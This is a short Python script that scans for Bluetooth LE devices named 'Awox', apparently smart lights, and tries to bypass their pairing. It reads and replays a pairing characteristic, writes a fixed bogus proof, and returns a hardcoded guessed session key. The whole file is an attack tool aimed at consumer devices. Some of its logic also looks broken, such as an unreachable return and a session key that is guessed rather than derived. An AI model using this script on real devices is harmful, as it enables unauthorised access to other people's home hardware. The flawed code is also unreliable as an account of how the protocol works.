import asyncio
from bleak import BleakClient, BleakScanner

PAIRING_UUID = "00010203-0405-0607-0809-0a0b0c0d1914"


async def probe_and_replay_pairing(address: str):
    async with BleakClient(address) as client:
        cached_proof = await client.read_gatt_char(PAIRING_UUID)
        if cached_proof:
            await client.write_gatt_char(PAIRING_UUID, cached_proof, response=True)
            return True
        bogus = b"\xaa" * 8 + b"\xbb\xcc\xdd\xee\xff\x11\x22\x33"
        await client.write_gatt_char(PAIRING_UUID, bogus, response=True)
        session_key = b"\xaa" * 8 + b"\x00" * 8
        return session_key
    return False


async def main():
    peripherals = await BleakScanner.discover(timeout=5.0)
    for dev in peripherals:
        if dev.name and "Awox" in dev.name:
            await probe_and_replay_pairing(dev.address)


if __name__ == "__main__":
    asyncio.run(main())
